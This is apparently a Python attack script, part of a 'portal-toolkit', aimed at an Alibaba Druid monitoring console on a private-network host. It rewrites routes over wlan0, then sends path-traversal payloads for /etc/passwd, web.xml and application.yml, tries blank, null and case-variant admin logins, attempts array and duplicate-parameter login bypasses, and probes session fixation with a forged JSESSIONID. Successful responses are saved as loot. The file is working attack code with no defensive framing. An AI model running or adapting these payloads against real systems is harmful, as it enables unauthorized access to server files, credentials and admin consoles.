import socket,subprocess,re,sys,time,os
BASE="/root/workspace/v5/portal-toolkit-v5"
LOG=open(os.path.join(BASE,"druid2.txt"),"a",encoding="utf-8")
def p(*a):
    s=" ".join(str(x) for x in a); print(s,flush=True); LOG.write(s+"\n"); LOG.flush()
P="10.101.0.3"; PORT=8888
def ipof():
    o=subprocess.run(["ip","addr","show","wlan0"],capture_output=True,text=True).stdout
    m=re.search(r"inet (\d+\.\d+\.\d+\.\d+)",o); return m.group(1) if m else None
def route():
    for c in (["ip","route","replace","172.25.0.0/16","dev","wlan0","scope","link","table","500"],
              ["ip","route","replace","10.101.0.0/24","via","172.25.0.1","dev","wlan0","table","500"],
              ["ip","rule","del","pref","7900"],["ip","rule","del","pref","7901"],
              ["ip","rule","add","to","10.101.0.3/32","lookup","500","pref","7900"],
              ["ip","rule","add","to","172.25.0.0/16","lookup","500","pref","7901"]):
        subprocess.run(c,capture_output=True)
def ready():
    if not ipof(): return False
    s=socket.socket(); s.settimeout(4)
    try: s.connect((P,80)); return True
    except Exception: return False
    finally: s.close()
def req(path,method="GET",data=None,hdr=None,t=8):
    s=socket.socket(); s.settimeout(t)
    try:
        s.connect((P,PORT))
        h={"Host":P+":"+str(PORT),"User-Agent":"Mozilla/5.0","Accept":"*/*","Connection":"close"}
        if hdr: h.update(hdr)
        b=""
        if method=="POST":
            b=data or ""; h["Content-Type"]="application/x-www-form-urlencoded"
            h["Content-Length"]=str(len(b))
        r=method+" "+path+" HTTP/1.0\r\n"+"".join(k+": "+v+"\r\n" for k,v in h.items())+"\r\n"+b
        s.sendall(r.encode())
        d=b""
        while len(d)<300000:
            c=s.recv(16384)
            if not c: break
            d+=c
        raw=d.decode("latin1","replace")
        head,_,bd=raw.partition("\r\n\r\n")
        code=0
        m=re.search(r"HTTP/[\d.]+\s+(\d+)",head)
        if m: code=int(m.group(1))
        return code,head,bd
    except Exception as e: return 0,"","ERR "+str(e)
    finally:
        try: s.close()
        except Exception: pass
def save(n,b):
    fn=os.path.join(BASE,"artifacts",n)
    open(fn,"w",encoding="utf-8").write(b); return fn
p("="*62); p("druid2 "+time.strftime("%H:%M:%S")); p("="*62)
for _ in range(7200):
    if ready(): break
    time.sleep(2)
else: p("等WiFi超时"); sys.exit(2)
route(); p("IP="+str(ipof()))
p("\n--- 1 ResourceServlet 匿名 ---")
for path in ["/druid/js/jquery.min.js","/druid/css/bootstrap.min.css"]:
    c,h,b=req(path); p("  %d %6dB %s"%(c,len(b),path)); time.sleep(1)
p("\n--- 2 路径穿越 ---")
TRAV=["/druid/js/../../../../etc/passwd","/druid/js/../../WEB-INF/web.xml",
 "/druid/js/..;/..;/..;/etc/passwd","/druid/css/..%2f..%2f..%2f..%2fetc%2fpasswd",
 "/druid/js/%2e%2e/%2e%2e/%2e%2e/etc/passwd","/druid/js/....//....//....//etc/passwd",
 "/druid/..;/..;/WEB-INF/web.xml","/druid/js/../../../WEB-INF/classes/application.yml"]
for path in TRAV:
    if not ready(): p("网断"); sys.exit(3)
    c,h,b=req(path)
    hit=("root:x:0:0" in b) or ("<web-app" in b) or ("loginUsername" in b)
    p("  %d %6dB %s %s"%(c,len(b),path[:50],"HIT" if hit else ""))
    if hit:
        fn=save("trav_"+re.sub(r'\W','_',path)[:38],b); p("       ->"+fn); p("       %r"%b[:300])
    time.sleep(1.2)
p("\n--- 3 边界口令 ---")
EDGE=[("",""),("null","null"),("admin","admin "),(" admin","admin"),("admin","ADMIN")]
for u,pw in EDGE:
    if not ready(): p("网断"); sys.exit(3)
    c,h,b=req("/druid/submitLogin","POST","loginUsername="+u+"&loginPassword="+pw)
    good=(c==200 and "error" not in b.lower())
    p("  %r/%r -> %d %dB %r%s"%(u,pw,c,len(b),b[:40]," OK" if good else ""))
    time.sleep(1.2)
p("\n--- 4 数组/重复参数 ---")
ARR=["loginUsername[]=admin&loginPassword[]=admin",
 "loginUsername=admin&loginUsername=x&loginPassword=admin&loginPassword=y",
 "loginUsername[]=admin&loginPassword=admin"]
for d in ARR:
    if not ready(): p("网断"); sys.exit(3)
    c,h,b=req("/druid/submitLogin","POST",d)
    good=(c==200 and "error" not in b.lower())
    p("  %d %dB %r %s"%(c,len(b),b[:35],"OK" if good else ""))
    time.sleep(1.2)
p("\n--- 5 JSESSIONID ---")
c,h,b=req("/druid/login.html",hdr={"Cookie":"JSESSIONID=AAAAAAAAAAAAAAAAAAAAAAAA"})
m=re.search(r"Set-Cookie:\s*([^;\r]+)",h,re.I)
got=m.group(1) if m else "(none)"
p("  自发ID -> %d %dB"%(c,len(b)))
p("  cookie: %s"%got)
p("\nDONE "+time.strftime("%H:%M:%S"))
